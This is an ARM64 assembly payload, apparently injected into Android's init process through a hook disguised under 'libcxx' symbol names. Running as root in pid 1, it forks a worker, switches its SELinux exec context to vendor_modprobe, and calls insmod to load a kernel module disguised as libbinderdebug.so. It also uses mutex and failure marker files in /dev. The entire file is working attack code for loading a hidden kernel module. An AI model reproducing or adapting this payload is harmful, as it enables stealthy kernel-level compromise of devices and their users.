    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mutex_file:
    .ascii "/dev/df\0"
    .skip 12, 0                            /* room for /dev/df<pid> */
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
fail_file:
    .ascii "/dev/dwfail\0"
    .skip 20, 0                            /* room for /dev/dwfail<8hex> */
attr_exec:
    .asciz "/proc/self/attr/exec"
exe_path:
    .asciz "/vendor/bin/insmod"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0                             /* pad to 64 bytes — longest candidate path */
    .balign 4
    .global libcxx_ko_target_off
    .global libcxx_mutex_off
    .global libcxx_fail_off
libcxx_mutex_off:
    .int mutex_file - libcxx_data
libcxx_fail_off:
    .int fail_file - libcxx_data
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x10, x11, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    mrs x9, nzcv
    stp x30, x9, [sp, #-16]!
    mov x11, xzr             // 0 = still init; 1 = worker/grandchild

    // Detect root uid = 0
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    // Detect init tid = 1
    // We need thread 1 to use the default namespace
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // To avoid later call of hook to execute payload, create file as mutex.
    // Mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL|O_CLOEXEC, 0)
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0

    // return if fail to open (file exist)
    tbnz    w0, #31, return
    mov     x8, #SYS_close
    svc     0

    sub     sp, sp, 16

    // syscall(SYS_gettid);
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    // clone(CLONE_CHILD_SETTID   |
    //       CLONE_CHILD_CLEARTID |
    //       SIGCHLD, 0, NULL, NULL, &ctid)
    mov     x8, SYS_clone
    add     x4, sp, 8           // ctid
    mov     x3, xzr              // newtls
    mov     x2, xzr              // ptid
    mov     x1, xzr              // stack
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    str     w0, [sp, 8]         // save id
    add     sp, sp, 16

    tbnz    w0, #31, fail       // clone failure leaves a failure marker
    cbnz    w0, return          // parent returns to init

    // ── worker child ──────────────────────────────────────────────────────
    mov     x11, #1
    sub     sp, sp, 32

    // Fork grandchild: set SELinux exec context → execve insmod
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    tbnz    w0, #31, fail
    cbnz    w0, myexit

    // ── grandchild: insmod the KO as vendor_modprobe ──────────────────────
    // open /proc/self/attr/exec
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, fail
    mov     x9, x0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx - 1
    mov     x0, x9
    mov     x8, #SYS_write
    svc     0
    mov     x10, x0
    mov     x0, x9
    mov     x8, #SYS_close
    svc     0
    cmp     x10, selinux_ctx_end - selinux_ctx - 1
    bne     fail

    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

fail:
    mov     x0, -100
    adr     x1, fail_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, #0600
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, fail_done
    mov     x8, #SYS_close
    svc     0
fail_done:
    cbz     x11, return         // init must return, never SYS_exit

myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

return:
    ldp x30, x9, [sp], #16
    msr nzcv, x9
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x10, x11, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
